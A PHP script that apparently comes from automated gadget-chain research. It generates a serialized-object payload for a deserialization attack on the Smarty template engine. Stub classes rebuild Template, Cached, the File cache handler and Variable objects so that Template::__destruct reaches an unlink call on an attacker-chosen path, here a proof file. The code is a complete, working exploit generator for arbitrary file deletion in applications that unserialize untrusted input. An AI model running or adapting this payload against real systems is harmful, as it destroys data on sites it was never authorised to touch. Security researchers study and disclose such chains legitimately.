<?php
/**
 * PHP deserialization-chain payload generator
 * project: smarty  chain: fd-2
 * chain: Smarty\Template::__destruct` (`Template.php:476`) → Template::getCached()` → `Cached::$handler = File`; `Cached::$lock_id` is a `Smarty\Variable`; `unlink()` coerces it via `Smarty\Variable::__toString()` (`Variable.php:69,71`) → same `@unlink` call site (`File.php:330`), argument resolved by a seco
 *
 * Complete PHP source: stub classes + __props property-name order table rebuild the object graph;
 * hunt_ws() serializes with manifest semantics (enums not deduped, object handles deduped as r:n); output is byte-identical to the manifest payload.
 * usage: php gen_fd-2.php > payload.ser
 */

namespace Smarty {
#[\AllowDynamicProperties]
class Template {
    public $smarty;
    public $tpl_vars;
    public $parent;
    public $config_vars;
    public $_var_stack;
    public $_config_stack;
    public $defaultScope;
    public $cache_id;
    public $compile_id;
    public $caching;
    public $compile_check;
    public $cache_lifetime;
    public $tplFunctions;
    public $debug;
    public $compiled;
    public $cached;
    public $compiler;
    public $source;
    public $template_resource;
    public $templateId;
    public $startRenderCallbacks;
    public $endRenderCallbacks;
    public $left_delimiter;
    public $right_delimiter;
    public $inheritance;
}

#[\AllowDynamicProperties]
class Smarty {
    public $smarty;
    public $tpl_vars;
    public $parent;
    public $config_vars;
    public $_var_stack;
    public $_config_stack;
    public $defaultScope;
    public $cache_id;
    public $compile_id;
    public $caching;
    public $compile_check;
    public $cache_lifetime;
    public $tplFunctions;
    public $debug;
    public $auto_literal;
    public $error_unassigned;
    public $_templateDirNormalized;
    public $_joined_template_dir;
    public $_configDirNormalized;
    public $_joined_config_dir;
    public $default_template_handler_func;
    public $default_config_handler_func;
    public $default_plugin_handler_func;
    public $_compileDirNormalized;
    public $_cacheDirNormalized;
    public $force_compile;
    public $use_sub_dirs;
    public $merge_compiled_includes;
    public $force_cache;
    public $left_delimiter;
    public $right_delimiter;
    public $literals;
    public $security_class;
    public $security_policy;
    public $debugging;
    public $debugging_ctrl;
    public $smarty_debug_id;
    public $debug_tpl;
    public $error_reporting;
    public $config_overwrite;
    public $config_booleanize;
    public $config_read_hidden;
    public $compile_locking;
    public $cache_locking;
    public $locking_timeout;
    public $default_resource_type;
    public $cacheResource;
    public $default_config_type;
    public $cache_modified_check;
    public $registered_plugins;
    public $registered_objects;
    public $registered_classes;
    public $registered_resources;
    public $registered_cache_resources;
    public $default_modifiers;
    public $escape_html;
    public $start_time;
    public $_parserdebug;
    public $_debug;
    public $template_dir;
    public $_processedTemplateDir;
    public $config_dir;
    public $_processedConfigDir;
    public $compile_dir;
    public $cache_dir;
    public $isMutingUndefinedOrNullWarnings;
    public $_resource_handlers;
    public $_cacheresource_handlers;
    public $extensions;
    public $BCPluginsAdapter;
    public $templates;
    public $runtimes;
    public $_caching_type;
}

#[\AllowDynamicProperties]
class Variable {
    public $value;
    public $step;
    public $total;
    public $first;
    public $last;
    public $key;
    public $show;
    public $iteration;
    public $index;
    public $nocache;
}
}

namespace Smarty\Template {
#[\AllowDynamicProperties]
class Cached {
    public $filepath;
    public $timestamp;
    public $exists;
    public $compile_id;
    public $processed;
    public $unifunc;
    public $has_nocache_code;
    public $file_dependency;
    public $valid;
    public $handler;
    public $cache_id;
    public $cache_lifetime;
    public $lock_id;
    public $is_locked;
    public $source;
    public $hashes;
    public $content;
}
}

namespace Smarty\Cacheresource {
#[\AllowDynamicProperties]
class File {
}
}

namespace {
define('HUNT_ENUM_DEDUP', false); // this chain: enums not deduped (repeated E:)
// no enums/internal-class objects in this chain; generation is fully standalone (framework not needed)

\ini_set('display_errors', 'stderr'); // errors to stderr; stdout carries only the payload

function setp($o, string $prop, $v): void {
    // 1) reflection write (works for internal classes / private props)
    foreach ([$o, "getParent"] as $_) {}
    try {
        $rp = new ReflectionProperty($o, $prop);
        $rp->setAccessible(true);
        $rp->setValue($o, $v);
        return;
    } catch (\Throwable $e) { }
    // 2) scoped closure (dynamic props)
    for ($c = new ReflectionClass($o); $c; $c = $c->getParentClass()) {
        try {
            Closure::bind(function () use ($o, $prop, $v) { $o->{$prop} = $v; }, $o, $c->getName())->__invoke();
            return;
        } catch (\Throwable $e) { }
    }
    // 3) direct assignment (when the internal class allows dynamic props)
    try { $o->{$prop} = $v; return; } catch (\Throwable $e) { }
    throw new RuntimeException("setp failed: " . get_class($o) . "::$prop");
}
class SOBJ { public $cn; public $props; public function __construct(string $c, array $p) { $this->cn = $c; $this->props = $p; } }
class DT { public $frag; public function __construct(string $f) { $this->frag = $f; } }
class EH { public $enum; public function __construct($e) { $this->enum = $e; } }
function enum_of($e) { return new EH($e); }
function hunt_ws($v, ?array &$seen = null, int &$n = 1): string {
    // manifest-semantics serialization: every value counted; enums emit full E: (not deduped); objects deduped by handle (second time r:n);
    // arrays always fully output; object properties follow the __props table (mangled names emitted as-is).
    if ($seen === null) $seen = [];
    $n++;
    if ($v === null) return 'N;';
    if (is_bool($v)) return $v ? 'b:1;' : 'b:0;';
    if (is_int($v)) return 'i:' . $v . ';';
    if (is_float($v) || is_string($v)) return serialize($v);
    if ($v instanceof DT) {
        $dk = 'dt:' . spl_object_id($v);
        if (isset($seen[$dk])) return 'r:' . $seen[$dk] . ';';
        $seen[$dk] = $n - 1;
        return $v->frag;
    }
    if ($v instanceof SOBJ) {
        // real-class wrapper: emit original manifest keys/values (unserialize maps them back onto real class props)
        $key = 'sobj:' . spl_object_id($v);
        if (isset($seen[$key])) return 'r:' . $seen[$key] . ';';
        $seen[$key] = $n - 1;
        $out = 'O:' . strlen($v->cn) . ':"' . $v->cn . '":' . count($v->props) . ':{';
        foreach ($v->props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    if ($v instanceof EH) {
        // enum wrapper: each payload node gets its own wrapper => full E:; r: refs share one wrapper => r:n
        $ek = 'eh:' . spl_object_id($v);
        if (isset($seen[$ek])) return 'r:' . $seen[$ek] . ';';
        $seen[$ek] = $n - 1;
        return serialize($v->enum);
    }
    if ($v instanceof \UnitEnum) return serialize($v);
    if (is_array($v)) {
        $out = 'a:' . count($v) . ':{';
        foreach ($v as $k => $val) $out .= serialize($k) . hunt_ws($val, $seen, $n);
        return $out . '}';
    }
    if (is_object($v)) {
        $key = spl_object_id($v);
        if (isset($seen[$key])) { return 'r:' . $seen[$key] . ';'; } // an r: occurrence itself takes a slot (already +1 on entry)
        $seen[$key] = $n - 1;
        if ($v instanceof \Serializable && !$v instanceof \UnitEnum) {
            $cn = get_class($v);
            if (!method_exists($cn, '__serialize')) {
                $data = $v->serialize();
                return 'C:' . strlen($cn) . ':"' . $cn . '":' . strlen($data) . ':{' . $data . '}';
            }
        }
        $cn = get_class($v);
        if (method_exists($cn, '__serialize') && !property_exists($v, '__props')) {
            // real-class __serialize: delegate to PHP native handling (incl. refs/enums)
            return serialize($v);
        }
        if (property_exists($v, '__props') && is_array($v->__props)) {
            $names = $v->__props;
            $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($names) . ':{';
            foreach ($names as $raw) {
                $sn = is_int($raw) ? 'p' . $raw : preg_replace('/[^A-Za-z0-9_]/', '_', preg_replace('/^\x00[^\x00]*\x00|^\x00\*\x00/', '', $raw));
                $val = $v->{$sn} ?? null;
                $out .= serialize($raw) . hunt_ws($val, $seen, $n);
            }
            return $out . '}';
        }
        $props = (array) $v;
        $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($props) . ':{';
        foreach ($props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    throw new RuntimeException('hunt_ws: unsupported type');
}

// ---------- object graph construction ----------
$v1 = (new \ReflectionClass('Smarty\\Template'))->newInstanceWithoutConstructor();
$v1->__props = ["\x00*\x00smarty", "tpl_vars", "parent", "config_vars", "\x00Smarty\\Data\x00_var_stack", "\x00Smarty\\Data\x00_config_stack", "\x00*\x00defaultScope", "cache_id", "compile_id", "caching", "compile_check", "cache_lifetime", "tplFunctions", "\x00Smarty\\TemplateBase\x00debug", "\x00Smarty\\Template\x00compiled", "\x00Smarty\\Template\x00cached", "\x00Smarty\\Template\x00compiler", "\x00Smarty\\Template\x00source", "template_resource", "templateId", "startRenderCallbacks", "endRenderCallbacks", "\x00Smarty\\Template\x00left_delimiter", "\x00Smarty\\Template\x00right_delimiter", "\x00Smarty\\Template\x00inheritance"];
$v2 = (new \ReflectionClass('Smarty\\Smarty'))->newInstanceWithoutConstructor();
$v2->__props = ["\x00*\x00smarty", "tpl_vars", "parent", "config_vars", "\x00Smarty\\Data\x00_var_stack", "\x00Smarty\\Data\x00_config_stack", "\x00*\x00defaultScope", "cache_id", "compile_id", "caching", "compile_check", "cache_lifetime", "tplFunctions", "\x00Smarty\\TemplateBase\x00debug", "auto_literal", "error_unassigned", "_templateDirNormalized", "_joined_template_dir", "_configDirNormalized", "_joined_config_dir", "default_template_handler_func", "default_config_handler_func", "\x00Smarty\\Smarty\x00default_plugin_handler_func", "_compileDirNormalized", "_cacheDirNormalized", "force_compile", "use_sub_dirs", "merge_compiled_includes", "force_cache", "\x00Smarty\\Smarty\x00left_delimiter", "\x00Smarty\\Smarty\x00right_delimiter", "literals", "security_class", "security_policy", "debugging", "debugging_ctrl", "smarty_debug_id", "debug_tpl", "error_reporting", "config_overwrite", "config_booleanize", "config_read_hidden", "compile_locking", "cache_locking", "locking_timeout", "default_resource_type", "\x00Smarty\\Smarty\x00cacheResource", "default_config_type", "cache_modified_check", "registered_plugins", "registered_objects", "registered_classes", "registered_resources", "\x00Smarty\\Smarty\x00registered_cache_resources", "default_modifiers", "escape_html", "start_time", "_parserdebug", "_debug", "\x00*\x00template_dir", "\x00*\x00_processedTemplateDir", "\x00*\x00config_dir", "\x00*\x00_processedConfigDir", "\x00*\x00compile_dir", "\x00*\x00cache_dir", "\x00Smarty\\Smarty\x00isMutingUndefinedOrNullWarnings", "_resource_handlers", "_cacheresource_handlers", "\x00Smarty\\Smarty\x00extensions", "\x00Smarty\\Smarty\x00BCPluginsAdapter", "\x00Smarty\\Smarty\x00templates", "\x00Smarty\\Smarty\x00runtimes", "\x00Smarty\\Smarty\x00_caching_type"];
setp($v2, "smarty", null);
setp($v2, "tpl_vars", []);
setp($v2, "parent", null);
setp($v2, "config_vars", []);
setp($v2, "_var_stack", []);
setp($v2, "_config_stack", []);
setp($v2, "defaultScope", 1);
setp($v2, "cache_id", null);
setp($v2, "compile_id", null);
setp($v2, "caching", 0);
setp($v2, "compile_check", 1);
setp($v2, "cache_lifetime", 3600);
setp($v2, "tplFunctions", []);
setp($v2, "debug", null);
setp($v2, "auto_literal", true);
setp($v2, "error_unassigned", false);
setp($v2, "_templateDirNormalized", false);
setp($v2, "_joined_template_dir", null);
setp($v2, "_configDirNormalized", false);
setp($v2, "_joined_config_dir", null);
setp($v2, "default_template_handler_func", null);
setp($v2, "default_config_handler_func", null);
setp($v2, "default_plugin_handler_func", null);
setp($v2, "_compileDirNormalized", false);
setp($v2, "_cacheDirNormalized", false);
setp($v2, "force_compile", false);
setp($v2, "use_sub_dirs", false);
setp($v2, "merge_compiled_includes", false);
setp($v2, "force_cache", false);
setp($v2, "left_delimiter", "{");
setp($v2, "right_delimiter", "}");
setp($v2, "literals", []);
setp($v2, "security_class", "Smarty\\Security");
setp($v2, "security_policy", null);
setp($v2, "debugging", false);
setp($v2, "debugging_ctrl", "NONE");
setp($v2, "smarty_debug_id", "SMARTY_DEBUG");
setp($v2, "debug_tpl", null);
setp($v2, "error_reporting", null);
setp($v2, "config_overwrite", true);
setp($v2, "config_booleanize", true);
setp($v2, "config_read_hidden", false);
setp($v2, "compile_locking", true);
setp($v2, "cache_locking", true);
setp($v2, "locking_timeout", 10);
setp($v2, "default_resource_type", "file");
setp($v2, "cacheResource", null);
setp($v2, "default_config_type", "file");
setp($v2, "cache_modified_check", false);
setp($v2, "registered_plugins", []);
setp($v2, "registered_objects", []);
setp($v2, "registered_classes", []);
setp($v2, "registered_resources", []);
setp($v2, "registered_cache_resources", []);
setp($v2, "default_modifiers", []);
setp($v2, "escape_html", false);
setp($v2, "start_time", 0);
setp($v2, "_parserdebug", false);
setp($v2, "_debug", null);
setp($v2, "template_dir", [0 => "./templates/"]);
setp($v2, "_processedTemplateDir", []);
setp($v2, "config_dir", [0 => "./configs/"]);
setp($v2, "_processedConfigDir", []);
setp($v2, "compile_dir", "./templates_c/");
setp($v2, "cache_dir", "./cache/");
setp($v2, "isMutingUndefinedOrNullWarnings", false);
setp($v2, "_resource_handlers", []);
setp($v2, "_cacheresource_handlers", []);
setp($v2, "extensions", []);
setp($v2, "BCPluginsAdapter", null);
setp($v2, "templates", []);
setp($v2, "runtimes", []);
setp($v2, "_caching_type", "file");
setp($v1, "smarty", $v2);
setp($v1, "tpl_vars", []);
setp($v1, "parent", null);
setp($v1, "config_vars", []);
setp($v1, "_var_stack", []);
setp($v1, "_config_stack", []);
setp($v1, "defaultScope", 1);
setp($v1, "cache_id", null);
setp($v1, "compile_id", null);
setp($v1, "caching", 0);
setp($v1, "compile_check", 1);
setp($v1, "cache_lifetime", 3600);
setp($v1, "tplFunctions", []);
setp($v1, "debug", null);
setp($v1, "compiled", null);
$v92 = (new \ReflectionClass('Smarty\\Template\\Cached'))->newInstanceWithoutConstructor();
$v92->__props = ["filepath", "timestamp", "exists", "compile_id", "\x00*\x00processed", "unifunc", "\x00Smarty\\Template\\GeneratedPhpFile\x00has_nocache_code", "file_dependency", "\x00Smarty\\Template\\Cached\x00valid", "handler", "cache_id", "cache_lifetime", "lock_id", "is_locked", "source", "hashes", "content"];
setp($v92, "filepath", null);
setp($v92, "timestamp", false);
setp($v92, "exists", false);
setp($v92, "compile_id", null);
setp($v92, "processed", false);
setp($v92, "unifunc", "");
setp($v92, "has_nocache_code", false);
setp($v92, "file_dependency", []);
setp($v92, "valid", null);
$v102 = (new \ReflectionClass('Smarty\\Cacheresource\\File'))->newInstanceWithoutConstructor();
$v102->__props = [];
setp($v92, "handler", $v102);
setp($v92, "cache_id", null);
setp($v92, "cache_lifetime", 0);
$v105 = (new \ReflectionClass('Smarty\\Variable'))->newInstanceWithoutConstructor();
$v105->__props = ["value", "step", "total", "first", "last", "key", "show", "iteration", "index", "\x00Smarty\\Variable\x00nocache"];
setp($v105, "value", "/data/phpggc-hunt/projects/smarty/exh/proof/fd-2-target.txt");
setp($v105, "step", null);
setp($v105, "total", null);
setp($v105, "first", null);
setp($v105, "last", null);
setp($v105, "key", null);
setp($v105, "show", null);
setp($v105, "iteration", null);
setp($v105, "index", null);
setp($v105, "nocache", false);
setp($v92, "lock_id", $v105);
setp($v92, "is_locked", true);
setp($v92, "source", null);
setp($v92, "hashes", []);
setp($v92, "content", null);
setp($v1, "cached", $v92);
setp($v1, "compiler", null);
setp($v1, "source", null);
setp($v1, "template_resource", null);
setp($v1, "templateId", null);
setp($v1, "startRenderCallbacks", []);
setp($v1, "endRenderCallbacks", []);
setp($v1, "left_delimiter", null);
setp($v1, "right_delimiter", null);
setp($v1, "inheritance", null);

echo hunt_ws($v1);
}
